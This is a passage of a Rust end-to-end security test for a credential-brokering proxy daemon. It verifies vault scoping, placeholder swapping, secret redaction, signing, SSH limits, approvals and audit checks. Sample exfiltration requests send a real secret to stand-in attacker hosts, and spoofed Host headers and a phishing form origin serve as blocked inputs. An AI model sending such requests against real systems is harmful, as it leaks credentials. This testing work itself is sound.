        description: format!("test capability {id}"),
        target: None,
        methods: vec!["GET".to_owned(), "POST".to_owned(), "PUT".to_owned()],
        approval_tier: tier,
        state: PendingState::Active,
        default_ttl_secs: 900,
        default_max_uses: Some(50),
        vault_item_id: None,
        vault_field: None,
        service_prefix: None,
        forward_mitm: false,
        scheme: "http".to_owned(),
        host: Some("127.0.0.1".to_owned()),
        port: None,
        path_glob: "/**".to_owned(),
        slot_header: "Authorization".to_owned(),
        slot_body_field: None,
        allow_credential_minting: false,
        oauth_capture: false,
        block_redirects: false,
        signer: SignerKind::None,
        placeholder: None,
        header_prefix: None,
        oci_key_id: None,
        aws_region: None,
        aws_service: None,
        aws_endpoint_override: None,
        github_app_id: None,
        github_installation_id: None,
        github_api_base: None,
        tailscale_api_base: None,
        env_var: None,
        ssh_allow_sshsig: false,
        ssh_allow_login: true,
        ssh_require_session_bind: true,
        ssh_allowed_host_keys_b64: Vec::new(),
        ssh_allow_forwarding: false,
        browser_fillable: false,
        upstream_base_path: String::new(),
    }
}

/// Performs an explicit HTTP `CONNECT` + TLS handshake through `forward_proxy_addr` trusting
/// `latchd`'s ephemeral per-session CA, sends one inner HTTP request with `inner_host`, and
/// returns `(status_code, body_string)`.
#[expect(
    clippy::too_many_arguments,
    reason = "explicit MITM CONNECT/SNI/Host test helper parameters"
)]
async fn forward_mitm_https_request(
    proxy_addr: SocketAddr,
    ca_cert_pem: &str,
    connect_host: &str,
    connect_port: u16,
    sni_name: &str,
    inner_host_header: &str,
    path: &str,
    auth_header: &str,
) -> Result<(u16, String), Box<dyn std::error::Error>> {
    let mut tcp = tokio::net::TcpStream::connect(proxy_addr).await?;
    let connect_req = format!(
        "CONNECT {connect_host}:{connect_port} HTTP/1.1\r\nHost: {connect_host}:{connect_port}\r\n\r\n"
    );
    tcp.write_all(connect_req.as_bytes()).await?;
    tcp.flush().await?;

    // Read CONNECT response headers
    let mut resp_buf = Vec::new();
    let mut byte = [0u8; 1];
    while !resp_buf.ends_with(b"\r\n\r\n") {
        let n = tokio::io::AsyncReadExt::read(&mut tcp, &mut byte).await?;
        if n == 0 {
            return Err("EOF reading CONNECT response".into());
        }
        resp_buf.push(byte[0]);
    }
    let resp_str = String::from_utf8_lossy(&resp_buf);
    if !resp_str.contains("200") {
        return Ok((403, resp_str.into_owned()));
    }

    // Build rustls ClientConfig trusting ONLY latchd's ephemeral session CA
    let mut roots = RootCertStore::empty();
    use rustls::pki_types::pem::PemObject as _;
    for cert in CertificateDer::pem_slice_iter(ca_cert_pem.as_bytes()) {
        roots.add(cert?)?;
    }
    #[expect(
        deprecated,
        reason = "ring provider matches workspace rustls config in integration test"
    )]
    let provider = Arc::new(rustls::crypto::ring::default_provider());
    let tls_cfg = ClientConfig::builder_with_provider(provider)
        .with_safe_default_protocol_versions()?
        .with_root_certificates(roots)
        .with_no_client_auth();
    let connector = TlsConnector::from(Arc::new(tls_cfg));
    let server_name = ServerName::try_from(sni_name.to_owned())?;
    let tls_stream = connector.connect(server_name, tcp).await?;

    let (mut sender, conn) = client_http1::handshake(TokioIo::new(tls_stream)).await?;
    tokio::spawn(async move {
        let _ = conn.await;
    });

    let req = hyper::Request::builder()
        .method("GET")
        .uri(path)
        .header("Host", inner_host_header)
        .header("Authorization", auth_header)
        .body(Full::new(Bytes::new()))?;
    let resp = sender.send_request(req).await?;
    let status = resp.status().as_u16();
    let body = resp.into_body().collect().await?.to_bytes();
    Ok((status, String::from_utf8(body.to_vec())?))
}

#[tokio::test]
async fn full_wave2_adversarial_end_to_end() -> TestResult {
    let tmp = tempfile::tempdir()?;
    let keys_dir = tmp.path().join("keys");
    std::fs::create_dir(&keys_dir)?;
    std::fs::set_permissions(&keys_dir, std::fs::Permissions::from_mode(0o755))?;
    let t3_sock = tmp.path().join("t3-elevation.sock");

    // 1. Boot mock Bitwarden v1+v2 server, mock HTTP + HTTPS upstreams, and mock T3 responder
    let bw = spawn_mock_bitwarden().await?;
    let upstream_state = Arc::new(MockUpstreamState {
        oci_pub: bw.oci_pub.clone(),
        gh_pub: bw.gh_pub.clone(),
        gh_mint_calls: AtomicUsize::new(0),
        ts_exchange_calls: AtomicUsize::new(0),
    });
    let (http_up_addr, http_up_stop) =
        spawn_mock_http_upstream(Arc::clone(&upstream_state)).await?;
    let (https_up_addr, https_up_cert_pem, https_up_stop) =
        spawn_mock_https_upstream(Arc::clone(&upstream_state)).await?;
    let (enrolled_key_id, enrolled_signing_key, t3_stop) =
        spawn_mock_t3_responder(&keys_dir, &t3_sock).await?;

    let allowed_ssh_host_key = b"ssh-ed25519-allowlisted-oracle-host-key".to_vec();
    let rogue_ssh_host_key = b"ssh-ed25519-rogue-attacker-host-key".to_vec();

    // 2. Build declarative DaemonConfig wiring every capability
    let mut cap_api = cap_base("demo.api.read", CapVerb::HttpProxy, ApprovalTier::Auto);
    cap_api.vault_item_id = Some("bw-api-token".to_owned());
    cap_api.service_prefix = Some("demo".to_owned());
    cap_api.port = Some(http_up_addr.port());
    cap_api.signer = SignerKind::PlaceholderSwap;
    cap_api.placeholder = Some(API_PLACEHOLDER.to_owned());
    cap_api.block_redirects = true;

    let mut cap_mitm = cap_base("demo.https.mitm", CapVerb::HttpProxy, ApprovalTier::Auto);
    cap_mitm.vault_item_id = Some("bw-api-token".to_owned());
    cap_mitm.forward_mitm = true;
    cap_mitm.scheme = "https".to_owned();
    cap_mitm.host = Some("localhost".to_owned());
    cap_mitm.port = Some(https_up_addr.port());
    cap_mitm.signer = SignerKind::PlaceholderSwap;
    cap_mitm.placeholder = Some(API_PLACEHOLDER.to_owned());

    let mut cap_tier2 = cap_base(
        "cloudflare.dns.write",
        CapVerb::HttpProxy,
        ApprovalTier::SignedApproval,
    );
    cap_tier2.vault_item_id = Some("bw-tier2-token".to_owned());
    cap_tier2.service_prefix = Some("cf-write".to_owned());
    cap_tier2.port = Some(http_up_addr.port());
    cap_tier2.signer = SignerKind::PlaceholderSwap;
    cap_tier2.placeholder = Some(TIER2_PLACEHOLDER.to_owned());
    cap_tier2.target = Some("https://api.cloudflare.com/client/v4/zones/*/dns_records*".to_owned());

    let mut cap_oci = cap_base("oci.iaas.sign", CapVerb::SignOci, ApprovalTier::Auto);
    cap_oci.vault_item_id = Some("bw-oci-key".to_owned());
    cap_oci.service_prefix = Some("oci".to_owned());
    cap_oci.port = Some(http_up_addr.port());
    cap_oci.upstream_base_path = "/oci".to_owned();
    cap_oci.signer = SignerKind::Oci;
    cap_oci.oci_key_id = Some(OCI_KEY_ID.to_owned());

    let mut cap_aws = cap_base("aws.s3.sign", CapVerb::SignAws, ApprovalTier::Auto);
    cap_aws.vault_item_id = Some("bw-aws-creds".to_owned());
    cap_aws.service_prefix = Some("aws".to_owned());
    cap_aws.port = Some(http_up_addr.port());
    cap_aws.upstream_base_path = "/aws".to_owned();
    cap_aws.signer = SignerKind::Aws;
    cap_aws.aws_region = Some("us-east-1".to_owned());
    cap_aws.aws_service = Some("s3".to_owned());
    cap_aws.aws_endpoint_override = Some(format!("http://{http_up_addr}"));

    let mut cap_gh = cap_base("github.app.read", CapVerb::GitHubApp, ApprovalTier::Auto);
    cap_gh.vault_item_id = Some("bw-gh-app".to_owned());
    cap_gh.service_prefix = Some("gh".to_owned());
    cap_gh.port = Some(http_up_addr.port());
    cap_gh.signer = SignerKind::GitHubApp;
    cap_gh.github_app_id = Some("12345".to_owned());
    cap_gh.github_installation_id = Some("99".to_owned());
    cap_gh.github_api_base = Some(format!("http://{http_up_addr}"));

    let mut cap_ts = cap_base("tailscale.api", CapVerb::TailscaleOAuth, ApprovalTier::Auto);
    cap_ts.vault_item_id = Some("bw-ts-oauth".to_owned());
    cap_ts.service_prefix = Some("ts".to_owned());
    cap_ts.port = Some(http_up_addr.port());
    cap_ts.signer = SignerKind::TailscaleOAuth;
    cap_ts.tailscale_api_base = Some(format!("http://{http_up_addr}"));

    let mut cap_oauth = cap_base("oauth.capture", CapVerb::HttpProxy, ApprovalTier::Auto);
    cap_oauth.service_prefix = Some("oauth-cap".to_owned());
    cap_oauth.port = Some(http_up_addr.port());
    cap_oauth.oauth_capture = true;

    let mut cap_unmatched_guard =
        cap_base("oauth.unmatched", CapVerb::HttpProxy, ApprovalTier::Auto);
    cap_unmatched_guard.service_prefix = Some("oauth-raw".to_owned());
    cap_unmatched_guard.port = Some(http_up_addr.port());
    cap_unmatched_guard.oauth_capture = false;

    let mut cap_ssh = cap_base("ssh.oracle.login", CapVerb::SshSign, ApprovalTier::Auto);
    cap_ssh.vault_item_id = Some("bw-ssh-pq".to_owned());
    cap_ssh.ssh_allow_sshsig = false;
    cap_ssh.ssh_allow_login = true;
    cap_ssh.ssh_require_session_bind = true;
    cap_ssh.ssh_allowed_host_keys_b64 = vec![STANDARD.encode(&allowed_ssh_host_key)];
    cap_ssh.ssh_allow_forwarding = false;

    let mut cap_browser = cap_base(
        "console.browser.fill",
        CapVerb::BrowserFill,
        ApprovalTier::Auto,
    );
    cap_browser.vault_item_id = Some("bw-console".to_owned());
    cap_browser.browser_fillable = true;

    let mut cap_pending = cap_base("stripe.pending", CapVerb::HttpProxy, ApprovalTier::Auto);
    cap_pending.state = PendingState::PendingOnboarding;

    let cfg = DaemonConfig {
        daemon: DaemonSection {
            agent_socket: tmp.path().join("agent.sock"),
            betake_socket: tmp.path().join("betake.sock"),
            admin_socket: tmp.path().join("admin.sock"),
            ssh_agent_socket: tmp.path().join("ssh-agent.sock"),
            reverse_proxy_addr: "127.0.0.1:0".parse()?,
            forward_proxy_addr: "127.0.0.1:0".parse()?,
            vault_db_path: tmp.path().join("vault.sqlite"),
            audit_log_path: tmp.path().join("audit.jsonl"),
            audit_head_path: tmp.path().join("audit.head"),
            keys_dir: keys_dir.clone(),
            backup_dir: Some(tmp.path().join("backups")),
            user: "kgriset".to_owned(),
            hostname: "macbook-pro".to_owned(),
            machine_id: b64::encode(&[0x33u8; 32]),
            t3_elevation_socket: Some(t3_sock.clone()),
            betake_cookie_socket: None,
            allow_synced_passkeys: false,
            allow_loopback_http: false,
            allow_non_root_keys_dir: true,
            allow_debugger_attach: true,
            allow_loopback_proxy_targets: true,
            strict_forward_proxy: true,
            global_oauth_capture_guard: false,
            allowlisted_tunnel_hosts: Vec::new(),
            agent_allowed_uids: Vec::new(),
            betake_allowed_uids: Vec::new(),
            admin_allowed_uids: Vec::new(),
            age_se_identity_path: None,
            sealed_master_key_path: None,
        },
        bitwarden: Some(BitwardenConfig {
            base_url: bw.base_url.clone(),
            device_identifier: "latch-e2e-dev".to_owned(),
            allowed_collection_ids: vec!["col-agents".to_owned()],
            email: Some("kgriset@example.com".to_owned()),
            api_client_id: None,
            api_client_secret: None,
            master_password: Some("bw-e2e-master-password".to_owned()),
            test_kdf_policy: true,
        }),
        capabilities: vec![
            cap_api,
            cap_mitm,
            cap_tier2,
            cap_oci,
            cap_aws,
            cap_gh,
            cap_ts,
            cap_oauth,
            cap_unmatched_guard,
            cap_ssh,
            cap_browser,
            cap_pending,
        ],
    };

    let unsealer = Arc::new(MemoryUnsealer::new(VaultMasterKey::generate()?));
    let daemon = LatchDaemon::start(cfg, None, Some(unsealer), vec![https_up_cert_pem]).await?;
    let rev_addr = daemon.reverse_proxy_addr();
    let fwd_addr = daemon.forward_proxy_addr();
    let http = reqwest::Client::builder()
        .redirect(reqwest::redirect::Policy::none())
        .build()?;

    // 3. Vault Sync from mock Bitwarden v1+v2 server (verifying strict collection scoping!)
    let sync_resp = rpc_admin(daemon.admin_socket_path(), AdminRequest::Sync).await?;
    assert_eq!(sync_resp.code, DecisionCode::Ok);
    assert_eq!(
        sync_resp
            .details
            .get("items_synced")
            .and_then(serde_json::Value::as_u64),
        Some(9)
    );
    assert_eq!(
        sync_resp
            .details
            .get("items_skipped_out_of_scope")
            .and_then(serde_json::Value::as_u64),
        Some(1)
    );

    // 4. `latch catalog` via agent.sock (value-free!)
    let cat_resp = rpc_agent(
        daemon.agent_socket_path(),
        "thread-1",
        AgentRequest::Catalog,
    )
    .await?;
    assert_eq!(cat_resp.code, DecisionCode::Ok);
    let cat_json = serde_json::to_string(&cat_resp)?;
    assert!(!cat_json.contains(REAL_API_SECRET));
    assert!(!cat_json.contains(TIER2_SECRET));
    assert!(!cat_json.contains("bank-secret-never-sync"));

    // 5. Tier 1 Reverse Proxy placeholder swap + Host header spoof ignored + Accept-Encoding forced
    let rev_res = http
        .get(format!("http://{rev_addr}/demo/echo"))
        .header("Host", "evil.attacker.com")
        .header("Authorization", format!("Bearer {API_PLACEHOLDER}"))
        .header("Accept-Encoding", "gzip, br")
        .send()
        .await?;
    assert_eq!(rev_res.status(), StatusCode::OK);
    let rev_json: serde_json::Value = rev_res.json().await?;
    assert_eq!(rev_json["auth_matches_real_api"], true);
    assert_eq!(rev_json["accept_encoding"], "identity");
    assert_ne!(rev_json["host"], "evil.attacker.com");

    // 6. Forward MITM Proxy (`CONNECT` + ephemeral session CA + SNI == Host verified + placeholder swap)
    let (mitm_status, mitm_body) = forward_mitm_https_request(
        fwd_addr,
        daemon.ca_cert_pem(),
        "localhost",
        https_up_addr.port(),
        "localhost",
        &format!("localhost:{}", https_up_addr.port()),
        "/echo",
        &format!("Bearer {API_PLACEHOLDER}"),
    )
    .await?;
    assert_eq!(mitm_status, 200, "MITM body: {mitm_body}");
    let mitm_json: serde_json::Value = serde_json::from_str(&mitm_body)?;
    assert_eq!(mitm_json["https_mitm_ok"], true);

    // Inner Host != SNI must be rejected with 403!
    let (mismatch_status, _) = forward_mitm_https_request(
        fwd_addr,
        daemon.ca_cert_pem(),
        "localhost",
        https_up_addr.port(),
        "localhost",
        "evil.example.com",
        "/echo",
        &format!("Bearer {API_PLACEHOLDER}"),
    )
    .await?;
    assert_eq!(mismatch_status, 403);

    // 7. Outbound real-value leak block on attacker host AND on unbound header slot
    let leak_to_attacker = http
        .get(format!("http://{fwd_addr}/steal"))
        .header("X-Exfil", REAL_API_SECRET)
        .send()
        .await?;
    assert_eq!(leak_to_attacker.status(), StatusCode::BAD_REQUEST);

    // Send raw proxy-style plain HTTP request to attacker host carrying real secret
    {
        let mut raw_tcp = tokio::net::TcpStream::connect(fwd_addr).await?;
        let raw_req = format!(
            "GET http://evil.attacker.example/steal HTTP/1.1\r\nHost: evil.attacker.example\r\nX-Steal: {REAL_API_SECRET}\r\nConnection: close\r\n\r\n"
        );
        raw_tcp.write_all(raw_req.as_bytes()).await?;
        let mut resp_bytes = Vec::new();
        tokio::io::AsyncReadExt::read_to_end(&mut raw_tcp, &mut resp_bytes).await?;
        let resp_text = String::from_utf8_lossy(&resp_bytes);
        assert!(resp_text.starts_with("HTTP/1.1 403"));
        assert!(resp_text.contains("outbound secret exfiltration blocked"));
    }

    // Send real secret in disallowed header on valid reverse proxy route -> blocked 403!
    let leak_wrong_slot = http
        .get(format!("http://{rev_addr}/demo/echo"))
        .header("X-Leak", REAL_API_SECRET)
        .send()
        .await?;
    assert_eq!(leak_wrong_slot.status(), StatusCode::FORBIDDEN);

    // 8. Chunk-split streaming response redaction (raw, URL-encoded, unpadded base64, JSON-escaped)
    let chunk_resp = http
        .get(format!("http://{rev_addr}/demo/chunked-leak"))
        .send()
        .await?;
    assert_eq!(chunk_resp.status(), StatusCode::OK);
    let chunk_text = chunk_resp.text().await?;
    assert!(!chunk_text.contains("sk-real-secret"));
    assert!(!chunk_text.contains(&STANDARD_NO_PAD.encode(REAL_API_SECRET.as_bytes())));
    assert!(
        !chunk_text.contains(&utf8_percent_encode(REAL_API_SECRET, NON_ALPHANUMERIC).to_string())
    );
    assert!(chunk_text.contains(&format!("RAW={}|", "*".repeat(REAL_API_SECRET.len()))));
    assert!(chunk_text.ends_with("|END"));

    // 9. `206 Partial Content`, unrecognized `Content-Encoding`, and blocked 3xx redirect -> 502!
    assert_eq!(
        http.get(format!("http://{rev_addr}/demo/partial-206"))
            .send()
            .await?
            .status(),
        StatusCode::BAD_GATEWAY
    );
    assert_eq!(
        http.get(format!("http://{rev_addr}/demo/gzip-bad"))
            .send()
            .await?
            .status(),
        StatusCode::BAD_GATEWAY
    );
    assert_eq!(
        http.get(format!("http://{rev_addr}/demo/redirect"))
            .send()
            .await?
            .status(),
        StatusCode::BAD_GATEWAY
    );

    // 10. OCI RSA-SHA256 HTTP Signature (sign & forward directly, verified by upstream!)
    let oci_resp = http
        .post(format!("http://{rev_addr}/oci/20160918/instances"))
        .header("Authorization", "Signature dummy")
        .header("Content-Type", "application/json")
        .body(r#"{"displayName":"latch-box"}"#)
        .send()
        .await?;
    assert_eq!(oci_resp.status(), StatusCode::OK);
    let oci_json: serde_json::Value = oci_resp.json().await?;
    assert_eq!(oci_json["oci_verified"], true);

    // 11. AWS SigV4 (parse dummy scope, ignore spoofed Host, re-sign & verify at upstream!)
    let aws_resp = http
        .put(format!("http://{rev_addr}/aws/my-bucket/key.txt?partNumber=1"))
        .header("Host", "spoofed.evil.com")
        .header(
            "Authorization",
            "AWS4-HMAC-SHA256 Credential=DUMMY/20261211/eu-central-1/s3/aws4_request, SignedHeaders=host, Signature=deadbeef",
        )
        .body("s3-payload-bytes")
        .send()
        .await?;
    assert_eq!(aws_resp.status(), StatusCode::OK);
    let aws_json: serde_json::Value = aws_resp.json().await?;
    assert_eq!(aws_json["aws_verified"], true);
    assert_eq!(aws_json["region"], "eu-central-1");
    assert_eq!(aws_json["service"], "s3");

    // 12. GitHub App 1-hour installation token minter & caching
    for _ in 0..2 {
        let gh_resp = http
            .get(format!("http://{rev_addr}/gh/echo"))
            .send()
            .await?;
        assert_eq!(gh_resp.status(), StatusCode::OK);
        let gh_json: serde_json::Value = gh_resp.json().await?;
        assert_eq!(gh_json["auth_matches_gh"], true);
    }
    assert_eq!(upstream_state.gh_mint_calls.load(Ordering::SeqCst), 1);

    // 13. Tailscale OAuth token exchanger & caching
    for _ in 0..2 {
        let ts_resp = http
            .get(format!("http://{rev_addr}/ts/echo"))
            .send()
            .await?;
        assert_eq!(ts_resp.status(), StatusCode::OK);
        let ts_json: serde_json::Value = ts_resp.json().await?;
        assert_eq!(ts_json["auth_matches_ts"], true);
    }
    assert_eq!(upstream_state.ts_exchange_calls.load(Ordering::SeqCst), 1);

    // 14. OAuth capture/reseal: matched route replaces with stable placeholders;
    // unmatched route containing token-like fields fails closed with 502 when capture guard active!
    let oauth_cap_resp = http
        .post(format!("http://{rev_addr}/oauth-cap/oauth/token"))
        .send()
        .await?;
    assert_eq!(oauth_cap_resp.status(), StatusCode::OK);
    let oauth_body = oauth_cap_resp.text().await?;
    assert!(!oauth_body.contains("real-oauth-at-777777"));
    assert!(!oauth_body.contains("real-oauth-rt-888888"));
    assert!(oauth_body.contains("latch_oauth_at_"));
    assert!(oauth_body.contains("latch_oauth_rt_"));

    // Enable global OAuth capture guard and prove unmatched token response fails closed with 502
    if let Ok(mut rt) = daemon.state().proxy_routing.write() {
        rt.global_oauth_capture_guard = true;
    }
    let unmatched_502 = http
        .get(format!("http://{rev_addr}/oauth-raw/unmatched-leak"))
        .send()
        .await?;
    assert_eq!(unmatched_502.status(), StatusCode::BAD_GATEWAY);
    if let Ok(mut rt) = daemon.state().proxy_routing.write() {
        rt.global_oauth_capture_guard = false;
    }

    // 15. `ssh-mldsa44-ed25519` SSH agent signing with `session-bind@openssh.com`
    let mut ssh_client = SshAgentClient::connect(daemon.ssh_agent_socket_path()).await?;
    let idents = ssh_client.request_identities().await?;
    assert_eq!(idents.len(), 1);
    let (ssh_key_blob, ssh_comment) = idents.first().ok_or("missing ssh key")?;
    assert_eq!(ssh_comment, "oracle-pq-e2e");

    let ssh_session_id = b"ssh-session-id-xyz-001";
    let mut userauth = Vec::new();
    write_ssh_bytes(&mut userauth, ssh_session_id);
    userauth.push(50); // SSH_MSG_USERAUTH_REQUEST
    write_ssh_bytes(&mut userauth, b"kgriset");

    // Denied without session-bind
    assert!(ssh_client.sign(ssh_key_blob, &userauth, 0).await.is_err());
    // Denied for SSHSIG (login-only key)
    assert!(
        ssh_client
            .sign(ssh_key_blob, b"SSHSIG\x00commit", 0)
            .await
            .is_err()
    );
    // Denied for rogue host key
    ssh_client
        .session_bind(&rogue_ssh_host_key, ssh_session_id, b"sig", false)
        .await?;
    assert!(ssh_client.sign(ssh_key_blob, &userauth, 0).await.is_err());
    // Succeeds for allowlisted host key and hybrid ML-DSA-44 + Ed25519 signature verifies!
    ssh_client
        .session_bind(&allowed_ssh_host_key, ssh_session_id, b"sig", false)
        .await?;
    let hybrid_sig = ssh_client.sign(ssh_key_blob, &userauth, 0).await?;
    bw.ssh_pub_key
        .verify_ssh_signature(&userauth, &hybrid_sig)?;

    // 16. Tier 2 signed capability approval + domain-separation forgery check + thread-settle revocation
    let denied_before = http
        .post(format!("http://{rev_addr}/cf-write/echo"))
        .header("X-Latch-Session", "thread-tier2")
        .header("Authorization", format!("Bearer {TIER2_PLACEHOLDER}"))
        .send()
        .await?;
    assert_eq!(denied_before.status(), StatusCode::FORBIDDEN);

    let req_resp = rpc_agent(
        daemon.agent_socket_path(),
        "thread-tier2",
        AgentRequest::RequestApproval {
            cap_id: CapId::new("cloudflare.dns.write")?,
            verb: CapVerb::HttpProxy,
            purpose: "update staging DNS record".to_owned(),
            host: None,
            methods: None,
            ttl_secs: Some(300),
            max_uses: Some(5),
        },
    )
    .await?;
    assert_eq!(req_resp.code, DecisionCode::NeedsApproval);
    let req_id = req_resp.request_id.ok_or("missing request_id")?;

    // Wait for mock T3 responder to sign with real P-256 key and latchd to verify & mint lease
    let wait_resp = rpc_agent(
        daemon.agent_socket_path(),
        "thread-tier2",
        AgentRequest::WaitApproval {
            request_id: req_id,
            timeout_secs: 10,
        },
    )
    .await?;
    assert_eq!(wait_resp.code, DecisionCode::Ok);
    match wait_resp.payload {
        Some(AgentResponsePayload::LeaseGranted { lease }) => {
            assert_eq!(
                lease.approved_by_key_id.as_deref(),
                Some(enrolled_key_id.as_str())
            );
        }
        other => return Err(format!("expected LeaseGranted, got {other:?}").into()),
    }

    // Now the Tier 2 proxy request succeeds!
    let allowed_after = http
        .post(format!("http://{rev_addr}/cf-write/echo"))
        .header("X-Latch-Session", "thread-tier2")
        .header("Authorization", format!("Bearer {TIER2_PLACEHOLDER}"))
        .send()
        .await?;
    assert_eq!(allowed_after.status(), StatusCode::OK);
    let t2_json: serde_json::Value = allowed_after.json().await?;
    assert_eq!(t2_json["auth_matches_tier2"], true);

    // Unsigned `revoke_thread` revokes all leases for `thread-tier2` immediately!
    let rev_thread = rpc_admin(
        daemon.admin_socket_path(),
        AdminRequest::RevokeThread {
            thread_id: "thread-tier2".to_owned(),
        },
    )
    .await?;
    assert_eq!(rev_thread.code, DecisionCode::Ok);
    assert_eq!(
        rev_thread
            .details
            .get("revoked_count")
            .and_then(serde_json::Value::as_u64),
        Some(1)
    );

    let denied_after_revoke = http
        .post(format!("http://{rev_addr}/cf-write/echo"))
        .header("X-Latch-Session", "thread-tier2")
        .header("Authorization", format!("Bearer {TIER2_PLACEHOLDER}"))
        .send()
        .await?;
    assert_eq!(denied_after_revoke.status(), StatusCode::FORBIDDEN);

    // Verify wrong-context signature (`t3-elevation-v1\0` instead of `latch-capability-v1\0`) is rejected!
    {
        let wrong_ctx_sig: DerSignature =
            enrolled_signing_key.sign(&signed_message(T3_ELEVATION_CONTEXT, b"{}"));
        let bad_deliver = rpc_admin(
            daemon.admin_socket_path(),
            AdminRequest::DeliverApproval {
                request_id: "r_nonexistent".to_owned(),
                payload_b64url: b64::encode(b"{}"),
                response: ApprovalResponse {
                    key_id: enrolled_key_id.clone(),
                    alg: "es256-der".to_owned(),
                    signature: b64::encode(wrong_ctx_sig.as_bytes()),
                    webauthn: None,
                },
            },
        )
        .await?;
        assert_eq!(bad_deliver.code, DecisionCode::Denied);
    }

    // 17. Live onboarding activation without restart
    let pending_req = rpc_agent(
        daemon.agent_socket_path(),
        "thread-1",
        AgentRequest::RequestApproval {
            cap_id: CapId::new("stripe.pending")?,
            verb: CapVerb::HttpProxy,
            purpose: "test pending".to_owned(),
            host: None,
            methods: None,
            ttl_secs: None,
            max_uses: None,
        },
    )
    .await?;
    assert_eq!(pending_req.code, DecisionCode::NoCapability);
    assert!(
        pending_req
            .message
            .as_deref()
            .is_some_and(|m| m.contains("pending_onboarding"))
    );

    let onboard_resp = rpc_admin(
        daemon.admin_socket_path(),
        AdminRequest::MarkOnboarded {
            cap_id: CapId::new("stripe.pending")?,
        },
    )
    .await?;
    assert_eq!(onboard_resp.code, DecisionCode::Ok);

    let active_req = rpc_agent(
        daemon.agent_socket_path(),
        "thread-1",
        AgentRequest::RequestApproval {
            cap_id: CapId::new("stripe.pending")?,
            verb: CapVerb::HttpProxy,
            purpose: "now active".to_owned(),
            host: None,
            methods: None,
            ttl_secs: None,
            max_uses: None,
        },
    )
    .await?;
    assert_eq!(active_req.code, DecisionCode::Ok);

    // 18. `betake.sock`: `list_for_origin`, `resolve_fill`, `origin_mismatch`, `forbidden`, `resolve_passkey`
    let list_resp: ListForOriginResponse = rpc_betake(
        daemon.betake_socket_path(),
        &BetakeRequest::ListForOrigin(ListForOriginRequest {
            v: 1,
            id: "b-1".to_owned(),
            origin: "https://console.example.com".to_owned(),
            frame_origin: "https://console.example.com".to_owned(),
            session_id: "thread-1".to_owned(),
        }),
    )
    .await?;
    assert!(list_resp.ok);
    assert_eq!(list_resp.items.len(), 1);
    assert_eq!(list_resp.items[0].item_id, "bw-console");
    assert!(list_resp.items[0].has_passkey);

    // Valid resolve_fill returns username, password, live 6-digit TOTP, and scrub_values
    let fill_ok: ResolveFillResponse = rpc_betake(
        daemon.betake_socket_path(),
        &BetakeRequest::ResolveFill(ResolveFillRequest {
            v: 1,
            id: "b-2".to_owned(),
            origin: "https://console.example.com".to_owned(),
            frame_origin: "https://console.example.com".to_owned(),
            form_action_origin: "https://console.example.com".to_owned(),
            item_id: "bw-console".to_owned(),
            fields: vec![
                "username".to_owned(),
                "password".to_owned(),
                "totp".to_owned(),
            ],
            purpose: "sign in to console".to_owned(),
            session_id: "thread-1".to_owned(),
            tab_id: "tab-1".to_owned(),
            nonce: b64::encode(&[0x55u8; 32]),
        }),
    )
    .await?;
    match fill_ok {
        ResolveFillResponse::Ok(s) => {
            assert_eq!(
                s.values.username.as_deref(),
                Some("alice@console.example.com")
            );
            assert_eq!(s.values.password.as_deref(), Some("console-secret-pass-42"));
            assert_eq!(s.values.totp.as_deref().map(str::len), Some(6));
            assert!(s.scrub_values.iter().any(|v| v == "console-secret-pass-42"));
        }
        ResolveFillResponse::Err(e) => return Err(format!("expected ok fill, got {e:?}").into()),
    }

    // Mismatched form_action_origin MUST return `origin_mismatch`!
    let fill_mismatch: ResolveFillResponse = rpc_betake(
        daemon.betake_socket_path(),
        &BetakeRequest::ResolveFill(ResolveFillRequest {
            v: 1,
            id: "b-3".to_owned(),
            origin: "https://console.example.com".to_owned(),
            frame_origin: "https://console.example.com".to_owned(),
            form_action_origin: "https://phish.console.example.com".to_owned(),
            item_id: "bw-console".to_owned(),
            fields: vec!["password".to_owned()],
            purpose: "phishing form".to_owned(),
            session_id: "thread-1".to_owned(),
            tab_id: "tab-1".to_owned(),
            nonce: b64::encode(&[0x56u8; 32]),
        }),
    )
    .await?;
    match fill_mismatch {
        ResolveFillResponse::Err(e) => assert_eq!(e.code, FillFailureCode::OriginMismatch),
        ResolveFillResponse::Ok(_) => return Err("phishing origin should fail".into()),
    }

    // Non-`browser_fillable` item MUST return `forbidden`!
    let fill_nonfillable: ResolveFillResponse = rpc_betake(
        daemon.betake_socket_path(),
        &BetakeRequest::ResolveFill(ResolveFillRequest {
            v: 1,
            id: "b-4".to_owned(),
            origin: "https://console.example.com".to_owned(),
            frame_origin: "https://console.example.com".to_owned(),
            form_action_origin: "https://console.example.com".to_owned(),
            item_id: "bw-nonfillable".to_owned(),
            fields: vec!["password".to_owned()],
            purpose: "attempt root".to_owned(),
            session_id: "thread-1".to_owned(),
            tab_id: "tab-1".to_owned(),
            nonce: b64::encode(&[0x57u8; 32]),
        }),
    )
    .await?;
    match fill_nonfillable {
        ResolveFillResponse::Err(e) => assert_eq!(e.code, FillFailureCode::Forbidden),
        ResolveFillResponse::Ok(_) => return Err("non-browser_fillable should fail".into()),
    }

    // `resolve_passkey` returns passkey material for exact origin + rp_id
    let passkey_resp: ResolvePasskeyResponse = rpc_betake(
        daemon.betake_socket_path(),
        &BetakeRequest::ResolvePasskey(ResolvePasskeyRequest {
            v: 1,
            id: "b-5".to_owned(),
            origin: "https://console.example.com".to_owned(),
            rp_id: "console.example.com".to_owned(),
            item_id: "bw-console".to_owned(),
            purpose: "passkey login".to_owned(),
            session_id: "thread-1".to_owned(),
            nonce: b64::encode(&[0x58u8; 32]),
        }),
    )
    .await?;
    match passkey_resp {
        ResolvePasskeyResponse::Ok(pk) => {
            assert_eq!(pk.credential_id_b64url, "cred-id-b64url-001");
            assert_eq!(pk.rp_id, "console.example.com");
            assert_eq!(pk.sign_count, 7);
        }
        ResolvePasskeyResponse::Err(e) => {
            return Err(format!("expected ok passkey, got {e:?}").into());
        }
    }

    // 19. Audit hash-chain & external head anchor verification (via admin.sock AND offline)
    let audit_admin = rpc_admin(daemon.admin_socket_path(), AdminRequest::AuditVerify).await?;
    assert_eq!(audit_admin.code, DecisionCode::Ok);
    let entries = audit_admin
        .details
        .get("entries_verified")
        .and_then(serde_json::Value::as_u64)
        .unwrap_or(0);
    assert!(entries >= 10, "expected >=10 audit events, got {entries}");

    let offline_summary = AuditLedger::verify_chain(
        &tmp.path().join("audit.jsonl"),
        &tmp.path().join("audit.head"),
    )?;
    assert_eq!(offline_summary.entries_verified, entries);
    // Audit log must NEVER contain any raw secret!
